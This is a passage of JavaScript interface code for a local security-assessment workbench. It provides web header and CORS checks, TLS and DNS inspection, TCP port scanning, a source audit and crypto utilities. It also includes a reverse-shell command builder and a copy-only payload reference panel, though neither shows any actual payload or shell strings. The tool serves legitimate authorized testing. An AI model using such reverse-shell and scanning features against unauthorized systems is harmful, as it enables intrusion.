 webPanel(){
  return `<div class="cs-card"><div class="cs-card-head"><div><h3>Web security baseline</h3><p>HTTPS/TLS, response headers, cookie flags, banners, and optional common TCP ports.</p></div><div class="cs-actions"><label class="cs-inline-check"><input id="csBaselinePorts" type="checkbox"> Common ports</label><button type="button" data-action="webBaseline">Run baseline</button></div></div><div id="csBaselineResult" class="cs-result"><div class="cs-empty">Run the baseline against the authorized target.</div></div></div>
  <div class="cs-card"><div class="cs-card-head"><div><h3>CORS policy check</h3><p>Sends a GET with an Origin header and an OPTIONS preflight. No credentials or cookies are sent.</p></div><div class="cs-actions"><input id="csCorsOrigin" class="cs-small-input" value="https://example.com" aria-label="Origin to test" spellcheck="false"><button type="button" data-action="webCors">Check CORS</button></div></div><div id="csCorsResult" class="cs-result"></div></div>
  <div class="cs-card"><div class="cs-card-head"><div><h3>HTTP methods</h3><p>Reads the Allow header from an OPTIONS request. Methods are not invoked.</p></div><button type="button" data-action="webMethods">Check methods</button></div><div id="csMethodsResult" class="cs-result"></div></div>
  <div class="cs-card"><div class="cs-card-head"><div><h3>security.txt</h3><p>Retrieves the RFC 9116 disclosure policy from /.well-known/security.txt.</p></div><button type="button" data-action="webSecurityTxt">Fetch security.txt</button></div><div id="csSecurityTxtResult" class="cs-result"></div></div>
  <div class="cs-card"><div class="cs-card-head"><div><h3>robots.txt and sitemaps</h3><p>Reads crawler directives and sitemap references.</p></div><button type="button" data-action="webRobots">Fetch robots.txt</button></div><div id="csRobotsResult" class="cs-result"></div></div>
  <div class="cs-card"><div class="cs-card-head"><div><h3>Technology fingerprint</h3><p>Identifies server, framework, CMS, and client libraries from one response.</p></div><button type="button" data-action="webFingerprint">Fingerprint</button></div><div id="csFingerprintResult" class="cs-result"></div></div>
  <div class="cs-card"><div class="cs-card-head"><div><h3>HTTP request inspector</h3><p>One user-initiated GET, HEAD, or OPTIONS request. Redirects are not followed.</p></div></div>
   <div class="cs-form-row"><label>Path<input id="csProbePath" value="/" spellcheck="false"></label><label>Method<select id="csProbeMethod"><option>GET</option><option>HEAD</option><option>OPTIONS</option></select></label></div>
   <label class="cs-block-label">Custom headers (JSON object, optional)<textarea id="csProbeHeaders" rows="2" spellcheck="false" placeholder='{"Accept":"application/json"}'></textarea></label>
   <div class="cs-actions"><button type="button" data-action="webProbe">Send request</button></div><div id="csProbeResult" class="cs-result"></div></div>`;
 }
 networkPanel(){
  return `<div class="cs-card"><div class="cs-card-head"><div><h3>DNS lookup</h3><p>Resolves public A/AAAA addresses and reverse DNS names.</p></div><button type="button" data-action="netDns">Resolve DNS</button></div><div id="csDnsResult" class="cs-result"></div></div>
  <div class="cs-card"><div class="cs-card-head"><div><h3>TLS certificate inspector</h3><p>Protocol, cipher, subject, issuer, validity, SANs, and SHA-256 fingerprint.</p></div><button type="button" data-action="netTls">Inspect certificate</button></div><div id="csTlsResult" class="cs-result"></div></div>
  <div class="cs-card"><div class="cs-card-head"><div><h3>TCP port scan</h3><p>Connection-only probes. Leave the list blank for common ports, or enter up to 128 ports.</p></div></div>
   <div class="cs-form-row"><label class="grow">Ports<input id="csPortList" placeholder="80,443,8080,8443" spellcheck="false"></label><label class="cs-inline-check"><input id="csPortBanners" type="checkbox"> Read passive banners</label><button type="button" data-action="netPorts">Scan ports</button></div><div id="csPortsResult" class="cs-result"></div></div>
  <div class="cs-card"><div class="cs-card-head"><div><h3>Certificate-transparency subdomains</h3><p>Queries public crt.sh certificate logs for names under the target domain.</p></div><button type="button" data-action="netSubdomains">Search CT logs</button></div><div id="csSubdomainsResult" class="cs-result"></div></div>`;
 }
 sourcePanel(){
  return `<div class="cs-card">
   <div class="cs-card-head"><div><h3>Source security audit</h3><p>Read-only heuristic review of the selected project. Files are read as text; project code is not executed and findings stay on this PC.</p></div></div>
   <div class="cs-source-toolbar"><span class="cs-root" id="csSourceRoot">Loading project…</span><button type="button" data-action="sourceChoose">Choose project</button><button type="button" class="primary" data-action="sourceScan" id="csSourceScanBtn">Scan project</button><button type="button" data-action="sourceExport" id="csSourceExport" disabled>Download report</button></div>
   <div class="cs-summary" id="csSourceSummary">
    ${LEVELS.map(level=>`<div class="cs-stat ${level}"><small>${level}</small><strong id="csSourceCount-${level}">—</strong></div>`).join('')}<div class="cs-stat"><small>Files reviewed</small><strong id="csSourceCount-files">—</strong></div>
   </div>
   <div class="cs-progress" id="csSourceProgress" hidden><i></i></div>
   <div class="cs-source-controls"><input id="csSourceSearch" type="search" placeholder="Filter by rule, title, or file…" aria-label="Filter source findings"><div class="cs-filters" role="group" aria-label="Filter by severity"><button type="button" data-source-level="all" aria-pressed="true">All</button>${LEVELS.map(level=>`<button type="button" data-source-level="${level}" aria-pressed="false">${level}</button>`).join('')}</div></div>
   <div id="csSourceResults" class="cs-results"><div class="cs-empty">Choose Scan project to run local, read-only checks. Findings are heuristics for review, not proof of exploitability.</div></div>
   <details class="cs-rules"><summary>Rule coverage (${RULES.length} checks)</summary><div class="cs-rule-list">${RULES.map(rule=>`<div>${severityBadge(rule.level)}<div><strong>${esc(rule.title)}</strong><small>${esc(rule.id)}</small></div></div>`).join('')}</div></details>
  </div>`;
 }
 cryptoPanel(){
  return `<div class="cs-grid-2">
   <section class="cs-card"><h3>Encoder / decoder</h3><p>Local text transformations. Input is limited to 100,000 characters.</p><textarea id="csCodecInput" rows="4" spellcheck="false" placeholder="Text to transform"></textarea><div class="cs-actions wrap"><button type="button" data-action="codec" data-op="base64e">Base64 encode</button><button type="button" data-action="codec" data-op="base64d">Base64 decode</button><button type="button" data-action="codec" data-op="urle">URL encode</button><button type="button" data-action="codec" data-op="urld">URL decode</button><button type="button" data-action="codec" data-op="hexe">Hex encode</button><button type="button" data-action="codec" data-op="hexd">Hex decode</button><button type="button" data-action="codec" data-op="htmle">HTML escape</button><button type="button" data-action="codec" data-op="rot13">ROT13</button></div><pre id="csCodecOutput" class="cs-pre"></pre><div class="cs-actions"><button type="button" class="quiet" data-action="copyCodec">Copy output</button></div></section>
   <section class="cs-card"><h3>Hash and HMAC</h3><p>Hash text with the local Python runtime, or compute an HMAC in the browser.</p><textarea id="csHashInput" rows="3" spellcheck="false" placeholder="Text to hash"></textarea><div class="cs-form-row"><label>Algorithm<select id="csHashAlgo">${['md5','sha1','sha256','sha384','sha512','sha3_256','blake2b'].map(a=>`<option>${a}</option>`).join('')}</select></label><button type="button" data-action="cryptoHash">Hash</button></div><label class="cs-block-label">HMAC key (optional, browser WebCrypto)<input id="csHmacKey" type="password" autocomplete="off" spellcheck="false"></label><div class="cs-actions"><button type="button" data-action="cryptoHmac">Compute HMAC-SHA-256</button></div><pre id="csHashOutput" class="cs-pre"></pre></section>
   <section class="cs-card"><h3>JWT decoder and verifier</h3><p>Decodes header and payload locally. Verification supports HS256/384/512 with a shared secret.</p><textarea id="csJwtInput" rows="4" spellcheck="false" placeholder="eyJhbGciOi..."></textarea><label class="cs-block-label">HMAC secret for verification<input id="csJwtSecret" type="password" autocomplete="off" spellcheck="false"></label><div class="cs-actions"><button type="button" data-action="jwtDecode">Decode</button><button type="button" data-action="jwtVerify">Verify signature</button></div><pre id="csJwtOutput" class="cs-pre"></pre></section>
   <section class="cs-card"><h3>Password strength</h3><p>Offline estimate only; it does not check breached-password corpora.</p><input id="csPasswordInput" type="password" autocomplete="new-password" spellcheck="false" placeholder="Password to evaluate"><div class="cs-meter" id="csPasswordMeter"><i></i></div><div id="csPasswordResult" class="cs-password-result">Enter a password to estimate entropy.</div></section>
   <section class="cs-card"><h3>Token generator</h3><p>Cryptographically random values from the browser CSPRNG.</p><div class="cs-form-row"><label>Length<input id="csTokenLength" type="number" min="8" max="256" value="32"></label><label>Alphabet<select id="csTokenAlphabet"><option value="hex">Hex</option><option value="base64url">Base64url</option><option value="alphanumeric">Alphanumeric</option><option value="numeric">Numeric</option><option value="uuid">UUID v4</option></select></label><button type="button" data-action="tokenGenerate">Generate</button></div><pre id="csTokenOutput" class="cs-pre"></pre><div class="cs-actions"><button type="button" class="quiet" data-action="copyToken">Copy token</button></div></section>
   <section class="cs-card"><h3>Hash identifier</h3><p>Identifies common hash formats by length, alphabet, and prefix.</p><textarea id="csHashIdInput" rows="3" spellcheck="false" placeholder="Paste a hash"></textarea><div class="cs-actions"><button type="button" data-action="hashIdentify">Identify</button></div><div id="csHashIdResult" class="cs-result"></div></section>
  </div>`;
 }
 payloadsPanel(){
  const categories=[...new Set(PAYLOADS.map(item=>item.category))];
  return `<div class="cs-card"><div class="cs-card-head"><div><h3>Payload and probe reference</h3><p>Copy-only test strings for manual use in an authorized assessment. McCode does not fire these at a target.</p></div></div><div class="cs-form-row"><input id="csPayloadSearch" type="search" placeholder="Search payloads…"><select id="csPayloadCategory"><option value="all">All categories</option>${categories.map(category=>`<option>${esc(category)}</option>`).join('')}</select></div><div id="csPayloadList" class="cs-payloads"></div></div>
  <div class="cs-card"><h3>Reverse-shell command builder</h3><p>Generates a command for a listener you control. It is not executed by the workbench.</p><div class="cs-form-row"><label>Listener host<input id="csShellHost" placeholder="10.0.0.5" spellcheck="false"></label><label>Port<input id="csShellPort" type="number" min="1" max="65535" value="4444"></label><label>Type<select id="csShellType"><option value="bash">Bash</option><option value="python">Python</option><option value="nc">Netcat</option><option value="powershell">PowerShell</option><option value="php">PHP</option></select></label><button type="button" data-action="shellBuild">Build</button></div><pre id="csShellOutput" class="cs-pre"></pre><div class="cs-actions"><button type="button" class="quiet" data-action="copyShell">Copy command</button></div><p class="cs-note">Use only on systems you are authorized to administer. Start the matching listener before running the generated command on the target.</p></div>`;
 }
 toolsPanel(){
  return `<div class="cs-card"><div class="cs-card-head"><div><h3>Professional tool inventory</h3><p>Detection uses PATH only. McCode does not install or silently invoke these tools.</p></div><button type="button" class="quiet" data-action="refreshTools">Refresh</button></div><div id="csToolsTable" class="cs-tools-table">Loading…</div></div>
  <div class="cs-card"><h3>Command builder</h3><p>Generate a reviewable command for the selected tool and target.</p><div class="cs-form-row"><label>Tool<select id="csToolSelect"></select></label><label class="grow">Target override<input id="csToolTarget" placeholder="Uses the workbench target" spellcheck="false"></label><button type="button" data-action="toolBuild">Build command</button></div><p class="cs-note" id="csToolNote"></p><textarea id="csToolCommand" rows="3" spellcheck="false" placeholder="Select a tool and choose Build command"></textarea><div class="cs-actions"><button type="button" class="quiet" data-action="toolCopy">Copy</button><button type="button" data-action="toolRun">Run in terminal</button></div><pre id="csToolOutput" class="cs-pre" hidden></pre></div>`;
 }
 reportsPanel(){
  return `<div class="cs-card"><div class="cs-card-head"><div><h3>Session report</h3><p>Exports the results collected in this workbench session. Source exports omit source lines and secret values by default.</p></div></div><div id="csReportSummary" class="cs-report-summary"></div><div class="cs-actions wrap"><button type="button" data-action="reportJson">Download JSON</button><button type="button" data-action="reportMarkdown">Download Markdown</button><button type="button" data-action="reportHtml">Download HTML</button><button type="button" class="quiet" data-action="reportClear">Clear session results</button></div></div>
  <div class="cs-card"><div class="cs-card-head"><h3>Assessment history</h3><button type="button" class="quiet" data-action="clearHistory">Clear history</button></div><div id="csHistoryList" class="cs-history"></div></div>`;
 }
 $(selector){return this.root?this.root.querySelector(selector):null}
 status(message,state='idle'){const node=this.$('#csStatus');if(node){node.textContent=message;node.dataset.state=state}}
 async api(path,body){const response=await fetch('/api'+path,{method:'POST',headers:{'Content-Type':'application/json','X-McCode':'1','X-McCode-Client':window.mcClientId||'cybersecurity'},body:JSON.stringify(body||{})});const data=await response.json().catch(()=>({}));if(!response.ok)throw new Error(data.detail||data.error||`Request failed (${response.status})`);return data}
 async get(path){const response=await fetch('/api'+path,{headers:{'X-McCode-Client':window.mcClientId||'cybersecurity'}});const data=await response.json().catch(()=>({}));if(!response.ok)throw new Error(data.detail||data.error||`Request failed (${response.status})`);return data}
 requireTarget(){const input=this.$('#csTarget');const value=String(input?.value||'').trim();if(!value)throw new Error('Enter a target URL or hostname first.');if(!this.$('#csAuthorized')?.checked)throw new Error('Confirm that you own this target or have permission to test it.');this.state.target=value;this.state.authorized=true;return value}
 async run(button,fn){const key=button.dataset.action||uid();if(this.state.busy[key])return;this.state.busy[key]=true;const original=button.textContent;button.disabled=true;button.classList.add('busy');try{await fn()}catch(error){this.status(error.message||String(error),'error')}finally{this.state.busy[key]=false;button.disabled=false;button.classList.remove('busy');button.textContent=original}}
 bind(){
  this.root.addEventListener('click',event=>{
   const tab=event.target.closest('[data-tab]');if(tab){this.switchTab(tab.dataset.tab);return}
   const level=event.target.closest('[data-source-level]');if(level){this.state.source.level=level.dataset.sourceLevel;this.renderSource();return}
   const button=event.target.closest('[data-action]');if(!button||button.disabled)return;
   const action=button.dataset.action;
   if(action==='close'){this.onClose?.();return}
   if(action==='sourceScan'){this.sourceScan();return}
   if(typeof this[action]==='function')this.run(button,()=>this[action](button));
  });
  this.root.addEventListener('input',event=>{
   if(event.target.id==='csSourceSearch')this.renderSource();
   if(event.target.id==='csPayloadSearch')this.renderPayloads();
   if(event.target.id==='csPasswordInput')this.updatePassword();
  });
  this.root.addEventListener('change',event=>{
   if(event.target.id==='csPayloadCategory')this.renderPayloads();
   if(event.target.id==='csToolSelect')this.updateToolNote();
  });
 }
 switchTab(id){
  this.root.querySelectorAll('[data-tab]').forEach(button=>button.setAttribute('aria-selected',String(button.dataset.tab===id)));
  this.root.querySelectorAll('[data-panel]').forEach(panel=>{panel.hidden=panel.dataset.panel!==id});
  if(id==='reports')this.renderReport();
  if(id==='source')this.renderSource();
  if(id==='overview'){this.renderRecent();this.renderInventory()}
  if(id==='tools')this.renderToolsTable();
 }
 async loadTools(){
  const node=this.$('#csToolInventory');if(node)node.textContent='Checking locally installed tools…';
  try{const data=await this.get('/cybersecurity/tools');this.state.tools=data.tools||{};this.renderInventory();this.renderToolsTable()}catch(error){if(node)node.textContent='Could not read the local security-tool inventory: '+error.message}
 }
 renderInventory(){
  const node=this.$('#csToolInventory');if(!node)return;const tools=this.state.tools;
  if(!tools){node.textContent='Tool inventory not loaded.';return}
  const entries=Object.entries(tools);const installed=entries.filter(([,item])=>item.available);
  node.innerHTML=`<div class="cs-inventory-summary"><strong>${installed.length}</strong> of ${entries.length} detected on PATH</div><div class="cs-chips">${entries.sort((a,b)=>Number(b[1].available)-Number(a[1].available)||a[0].localeCompare(b[0])).map(([id,item])=>`<span class="cs-chip ${item.available?'yes':'no'}" title="${attr(item.path||'Not found on PATH')}">${item.available?'●':'○'} ${esc(TOOL_NAMES[id]||id)}</span>`).join('')}</div>`;
 }
 renderToolsTable(){
  const node=this.$('#csToolsTable');if(!node)return;const tools=this.state.tools;
  if(!tools){node.textContent='Tool inventory not loaded. Choose Refresh.';return}
  node.innerHTML=`<div class="cs-tool-row head"><span>Tool</span><span>Status</span><span>Path</span></div>`+Object.entries(tools).sort((a,b)=>Number(b[1].available)-Number(a[1].available)||a[0].localeCompare(b[0])).map(([id,item])=>`<div class="cs-tool-row"><span>${esc(TOOL_NAMES[id]||id)}</span><span class="${item.available?'yes':'no'}">${item.available?'installed':'not found'}</span><code>${esc(item.path||'—')}</code></div>`).join('');
 }
 addHistory(type,target,summary,data){const entry={id:uid(),at:new Date().toISOString(),type,target:String(target||'').slice(0,300),summary:String(summary||'').slice(0,300),data:data??null};this.state.history=[entry,...this.state.history].slice(0,25);saveHistory(this.state.history);this.renderRecent();this.renderReport()}
 renderRecent(){const node=this.$('#csRecent');if(!node)return;const items=this.state.history.slice(0,5);node.innerHTML=items.length?items.map(entry=>this.historyHTML(entry)).join(''):'<div class="cs-empty">No assessments recorded yet.</div>'}
 renderHistory(){const node=this.$('#csHistoryList');if(!node)return;node.innerHTML=this.state.history.length?this.state.history.map(entry=>this.historyHTML(entry,true)).join(''):'<div class="cs-empty">No assessments recorded yet.</div>'}
 historyHTML(entry,full=false){return `<details class="cs-history-item"><summary><span><strong>${esc(entry.type)}</strong><small>${esc(entry.target||'local project')}</small></span><time>${esc(new Date(entry.at).toLocaleString())}</time></summary><p>${esc(entry.summary)}</p>${full&&entry.data?`<pre class="cs-pre">${pretty(entry.data)}</pre>`:''}</details>`}
 clearHistory(){this.state.history=[];saveHistory([]);this.renderRecent();this.renderHistory();this.status('Assessment history cleared.')}
 renderPayloads(){
  const node=this.$('#csPayloadList');if(!node)return;const term=String(this.$('#csPayloadSearch')?.value||'').trim().toLowerCase();const category=this.$('#csPayloadCategory')?.value||'all';
  const items=PAYLOADS.map((item,index)=>({...item,index})).filter(item=>(category==='all'||item.category===category)&&(!term||`${item.name} ${item.category} ${item.value} ${item.note}`.toLowerCase().includes(term)));
  node.innerHTML=items.length?items.map(item=>`<article class="cs-payload"><div><div class="cs-payload-meta"><strong>${esc(item.name)}</strong><span>${esc(item.category)}</span></div><p>${esc(item.note)}</p><code>${esc(item.value)}</code></div><button type="button" class="quiet" data-action="copyPayload" data-index="${item.index}">Copy</button></article>`).join(''):'<div class="cs-empty">No payloads match the filter.</div>';
 }
 copyPayload(button){const item=PAYLOADS[Number(button.dataset.index)];if(item)copyText(item.value).then(ok=>this.status(ok?'Payload copied to clipboard.':'Could not access the clipboard.','complete'))}
 renderToolOptions(){const select=this.$('#csToolSelect');if(!select)return;select.innerHTML=TOOL_TEMPLATES.map(tool=>`<option value="${tool.id}">${esc(tool.name)} — ${esc(tool.category)}</option>`).join('');this.updateToolNote()}
 updateToolNote(){const id=this.$('#csToolSelect')?.value;const tool=TOOL_TEMPLATES.find(item=>item.id===id);const note=this.$('#csToolNote');if(note)note.textContent=tool?tool.note:''}
 renderSource(){
  const source=this.state.source;const counts={critical:0,high:0,medium:0,low:0,info:0};for(const finding of source.findings)counts[finding.level]=(counts[finding.level]||0)+1;
  for(const level of LEVELS){const node=this.$(`#csSourceCount-${level}`);if(node)node.textContent=source.hasRun?counts[level]:'—'}
  const files=this.$('#csSourceCount-files');if(files)files.textContent=source.hasRun?source.fileCount:'—';
  this.root.querySelectorAll('[data-source-level]').forEach(button=>button.setAttribute('aria-pressed',String(button.dataset.sourceLevel===source.level)));
  const node=this.$('#csSourceResults');if(!node)return;const term=String(this.$('#csSourceSearch')?.value||'').trim().toLowerCase();
  if(!source.findings.length){node.innerHTML=`<div class="cs-empty">${source.hasRun?'No matching risk patterns were detected by these static checks. Review the limits below; this is not a security certification.':'Choose Scan project to check the selected workspace. Findings are heuristics for review, not proof of exploitability.'}</div>`;return}
  const visible=source.findings.filter(item=>(source.level==='all'||item.level===source.level)&&`${item.title} ${item.path} ${item.id}`.toLowerCase().includes(term));
  if(!visible.length){node.innerHTML='<div class="cs-empty">No findings match these filters.</div>';return}
  const limit=300;node.innerHTML=visible.slice(0,limit).map(item=>`<details class="cs-finding"><summary>${severityBadge(item.level)}<span class="cs-finding-title">${esc(item.title)}<small>${esc(item.path)}:${item.line} · ${esc(item.id)}</small></span></summary><div class="cs-finding-body"><p>${esc(item.why)}</p><p class="cs-fix"><strong>Suggested next step:</strong> ${esc(item.fix)}</p><details><summary>Show source line</summary><code class="cs-evidence">${esc(item.evidence)}</code></details></div></details>`).join('')+(visible.length>limit?`<div class="cs-empty">Showing the first ${limit} of ${visible.length} findings. Use filters or export the report to review the rest.</div>`:'');
 }
 collectReport(){return{generated_at:new Date().toISOString(),tool:'McCode CyberSecurity workbench',target:this.state.target||'',baseline:this.state.baseline,cors:this.state.cors,methods:this.state.methods,securitytxt:this.state.securitytxt,robots:this.state.robots,fingerprint:this.state.fingerprint,probe:this.state.probe,dns:this.state.dns,tls:this.state.tls,ports:this.state.ports,subdomains:this.state.subdomains,source:{files_reviewed:this.state.source.fileCount,findings:this.state.source.findings.map(({id,level,title,path,line,why,fix})=>({id,level,title,path,line,why,fix}))},history:this.state.history}}
 renderReport(){
  const node=this.$('#csReportSummary');if(node){const sourceFindings=this.state.source.findings.length;const webFindings=(this.state.baseline?.summary?.findings)||0;node.innerHTML=`<div class="cs-report-grid"><div><strong>${webFindings}</strong><span>baseline findings</span></div><div><strong>${sourceFindings}</strong><span>source findings</span></div><div><strong>${this.state.ports?.open_count??'—'}</strong><span>open ports</span></div><div><strong>${this.state.history.length}</strong><span>history entries</span></div></div>`}
  this.renderHistory();
 }
}
function workspaceLeaf(path){return String(path||'').replace(/[\\/]+$/,'').split(/[\\/]/).pop()||''}
function looksLikeBuildOutput(path){return /^(?:build|dist|release|target|out|[^\\/]*[-_](?:build|dist)(?:[-_].*)?)$/i.test(workspaceLeaf(path))}
Object.assign(Workbench.prototype,{
 async webBaseline(){
  const target=this.requireTarget();const check_ports=!!this.$('#csBaselinePorts')?.checked;this.status('Running the web security baseline…','scanning');
  const data=await this.api('/cybersecurity/scan',{target,authorized:true,check_ports});this.state.baseline=data;this.renderBaseline();
  const open=(data.ports||[]).filter(port=>port.state==='open').length;
  this.addHistory('Web baseline',target,`${data.summary.findings} findings · ${data.summary.passed} passed${check_ports?` · ${open} open ports`:''}`,{summary:data.summary,http_status:data.http_status,ports:data.ports});
  this.status(`Baseline complete · ${data.summary.findings} findings · ${data.summary.passed} checks passed.`,data.summary.findings?'complete':'clean');
 },
 renderBaseline(){
  const data=this.state.baseline;if(!data)return;const node=this.$('#csBaselineResult');if(!node)return;const open=(data.ports||[]).filter(port=>port.state==='open');
  node.innerHTML=`<div class="cs-result-summary"><strong>${data.summary.findings}</strong> findings · <strong>${data.summary.passed}</strong> passed · HTTP ${esc(data.http_status??'unavailable')} · ${esc(data.target)}</div><div class="cs-checks">${checksHTML(data.checks)}</div>${data.ports?.length?`<details class="cs-details" open><summary>TCP connection checks (${open.length} open of ${data.ports.length})</summary><div class="cs-port-grid">${data.ports.map(port=>`<span class="${port.state==='open'?'open':''}">${port.port}${port.service?' · '+esc(port.service):''}<small>${esc(port.state)}</small></span>`).join('')}</div></details>`:''}<details class="cs-details"><summary>Target, scope, certificate, and connection details</summary><pre class="cs-pre">${pretty({target:data.target,addresses:data.addresses,checked_at:data.checked_at,scope:data.scope,certificate:data.certificate,certificate_error:data.certificate_error,request_error:data.request_error,location:data.location})}</pre></details>`;
 },
 async webCors(){
  const target=this.requireTarget();const origin=String(this.$('#csCorsOrigin')?.value||'https://example.com').trim();this.status('Checking CORS policy…','scanning');
  const data=await this.api('/cybersecurity/cors',{target,authorized:true,origin});this.state.cors=data;
  const node=this.$('#csCorsResult');node.innerHTML=`<div class="cs-result-summary">Origin tested: <code>${esc(data.origin_tested)}</code> · HTTP ${esc(data.status_code??'unavailable')} · ACAO: <code>${esc(data.acao||'(none)')}</code></div><div class="cs-checks">${checksHTML(data.checks)}</div><details class="cs-details"><summary>Preflight response</summary><pre class="cs-pre">${pretty(data.preflight)}</pre></details>`;
  this.addHistory('CORS check',target,`${data.acao||'No ACAO'}${data.acac?' · credentials '+data.acac:''}`,{origin:data.origin_tested,acao:data.acao,acac:data.acac,checks:data.checks});this.status('CORS check complete.','complete');
 },
 async webMethods(){
  const target=this.requireTarget();this.status('Reading allowed HTTP methods…','scanning');const data=await this.api('/cybersecurity/methods',{target,authorized:true});this.state.methods=data;
  const node=this.$('#csMethodsResult');node.innerHTML=`<div class="cs-result-summary">HTTP ${esc(data.status_code??'unavailable')} · Allow: <code>${esc(data.allow_raw||'(not advertised)')}</code></div><div class="cs-checks">${checksHTML(data.checks)}</div>`;
  this.addHistory('HTTP methods',target,data.allow.join(', ')||'No Allow header',{allow:data.allow,status:data.status_code});this.status('HTTP method check complete.','complete');
 },
 async webSecurityTxt(){
  const target=this.requireTarget();this.status('Fetching security.txt…','scanning');const data=await this.api('/cybersecurity/securitytxt',{target,authorized:true});this.state.securitytxt=data;
  const fields=Object.entries(data.fields||{});const node=this.$('#csSecurityTxtResult');
  node.innerHTML=data.present?`<div class="cs-result-summary">Found at <code>${esc(data.source)}</code> · HTTP ${esc(data.status_code)}</div>${fields.length?`<div class="cs-fields">${fields.map(([key,values])=>`<div><strong>${esc(key)}</strong><span>${values.map(esc).join('<br>')}</span></div>`).join('')}</div>`:'<div class="cs-empty">The file was present but contained no recognized fields.</div>'}<details class="cs-details"><summary>Raw security.txt</summary><pre class="cs-pre">${esc(data.raw)}</pre></details>`:`<div class="cs-empty">No security.txt found at /.well-known/security.txt or /security.txt (HTTP ${esc(data.status_code??'unavailable')}). Consider publishing a disclosure contact.</div>`;
  this.addHistory('security.txt',target,data.present?`Present at ${data.source}`:'Not found',{present:data.present,fields:data.fields});this.status('security.txt check complete.','complete');
 },
 async webRobots(){
  const target=this.requireTarget();this.status('Fetching robots.txt…','scanning');const data=await this.api('/cybersecurity/robots',{target,authorized:true});this.state.robots=data;
  const node=this.$('#csRobotsResult');
  node.innerHTML=data.present?`<div class="cs-result-summary">HTTP ${esc(data.status_code)} · ${data.groups.length} user-agent groups · ${data.sitemaps.length} sitemaps</div>${data.groups.map(group=>`<div class="cs-robots-group"><strong>User-agent: ${group.user_agents.map(esc).join(', ')}</strong>${group.rules.length?`<ul>${group.rules.map(rule=>`<li><code>${esc(rule.directive)}</code> ${esc(rule.path)}</li>`).join('')}</ul>`:'<p>No allow/disallow rules.</p>'}</div>`).join('')}${data.sitemaps.length?`<div class="cs-fields"><div><strong>Sitemaps</strong><span>${data.sitemaps.map(esc).join('<br>')}</span></div></div>`:''}<details class="cs-details"><summary>Raw robots.txt</summary><pre class="cs-pre">${esc(data.raw)}</pre></details>`:`<div class="cs-empty">No robots.txt found (HTTP ${esc(data.status_code??'unavailable')}).</div>`;
  this.addHistory('robots.txt',target,data.present?`${data.groups.length} groups · ${data.sitemaps.length} sitemaps`:'Not found',{present:data.present,sitemaps:data.sitemaps});this.status('robots.txt check complete.','complete');
 },
 async webFingerprint(){
  const target=this.requireTarget();this.status('Fingerprinting the origin…','scanning');const data=await this.api('/cybersecurity/fingerprint',{target,authorized:true});this.state.fingerprint=data;
  const node=this.$('#csFingerprintResult');const tech=data.technologies||[];
  node.innerHTML=`<div class="cs-result-summary">HTTP ${esc(data.status_code)} · ${tech.length} technologies · ${esc(data.elapsed_ms)} ms</div>${tech.length?`<div class="cs-tech-grid">${tech.map(item=>`<article><div><strong>${esc(item.name)}</strong><span>${esc(item.category)} · ${esc(item.confidence)}</span></div><code>${esc(item.evidence)}</code></article>`).join('')}</div>`:'<div class="cs-empty">No technology signatures matched.</div>'}<details class="cs-details"><summary>Response headers and cookie names</summary><pre class="cs-pre">${pretty({headers:data.headers,cookies:data.cookies})}</pre></details>`;
  this.addHistory('Technology fingerprint',target,tech.map(item=>item.name).join(', ')||'No signatures',{technologies:tech});this.status('Fingerprint complete.','complete');
 },
 async webProbe(){
  const target=this.requireTarget();const path=String(this.$('#csProbePath')?.value||'/');const method=String(this.$('#csProbeMethod')?.value||'GET');let headers={};
  const raw=String(this.$('#csProbeHeaders')?.value||'').trim();if(raw){try{headers=JSON.parse(raw)}catch{throw new Error('Custom headers must be a valid JSON object.')}}
  this.status(`Sending ${method} ${path}…`,'scanning');const data=await this.api('/cybersecurity/probe',{target,authorized:true,path,method,headers});this.state.probe=data;
  const node=this.$('#csProbeResult');node.innerHTML=`<div class="cs-result-summary">${esc(data.method)} <code>${esc(data.url)}</code> · HTTP ${esc(data.status_code??'unavailable')} · ${esc(data.elapsed_ms)} ms · ${esc(data.body_bytes)} bytes${data.truncated?' (truncated)':''}</div>${data.error?`<div class="cs-error">${esc(data.error)}</div>`:''}<details class="cs-details" open><summary>Response headers</summary><pre class="cs-pre">${pretty(data.headers)}</pre></details><details class="cs-details" open><summary>Body preview</summary><pre class="cs-pre">${esc(data.body_preview||'(empty)')}</pre></details>`;
  this.addHistory('HTTP request',target,`${method} ${path} · HTTP ${data.status_code??'error'}`,{url:data.url,method,status:data.status_code,elapsed_ms:data.elapsed_ms});this.status('HTTP request complete.','complete');
 },
 async netDns(){
  const target=this.requireTarget();this.status('Resolving public DNS records…','scanning');const data=await this.api('/cybersecurity/dns',{target,authorized:true});this.state.dns=data;
  const node=this.$('#csDnsResult');node.innerHTML=`<div class="cs-result-summary">${esc(data.host)} · ${data.records.length} addresses</div><div class="cs-table">${data.records.map(record=>`<div><span>${esc(record.address)}</span><span>${esc(record.family)}</span><code>${esc(record.reverse||'no reverse record')}</code></div>`).join('')}</div>`;
  this.addHistory('DNS lookup',target,`${data.records.length} addresses`,{host:data.host,records:data.records});this.status('DNS lookup complete.','complete');
 },
 async netTls(){
  const target=this.requireTarget();this.status('Inspecting the TLS certificate…','scanning');const data=await this.api('/cybersecurity/tls',{target,authorized:true});this.state.tls=data;const cert=data.certificate;
  const node=this.$('#csTlsResult');node.innerHTML=`<div class="cs-result-summary">${esc(data.host)}:${data.port} · ${esc(cert.tls_version)} · ${esc(cert.days_remaining)} days remaining</div><div class="cs-fields">${[['Subject',cert.subject],['Issuer',cert.issuer],['Valid from',cert.not_before],['Valid until',cert.expires_at],['Cipher',cert.cipher?`${cert.cipher.name} (${cert.cipher.bits} bits)`:''],['Serial',cert.serial_number],['SHA-256 fingerprint',cert.sha256_fingerprint],['Subject alternative names',(cert.subject_alt_names||[]).join(', ')]].map(([key,value])=>`<div><strong>${esc(key)}</strong><span>${esc(value||'—')}</span></div>`).join('')}</div>`;
  this.addHistory('TLS inspection',target,`${cert.tls_version} · expires ${cert.expires_at}`,{host:data.host,port:data.port,certificate:cert});this.status('TLS inspection complete.','complete');
 },
 async netPorts(){
  const target=this.requireTarget();const ports=String(this.$('#csPortList')?.value||'').trim();const banners=!!this.$('#csPortBanners')?.checked;this.status('Scanning TCP ports with connection-only probes…','scanning');
  const data=await this.api('/cybersecurity/ports',{target,authorized:true,ports:ports||null,banners});this.state.ports=data;
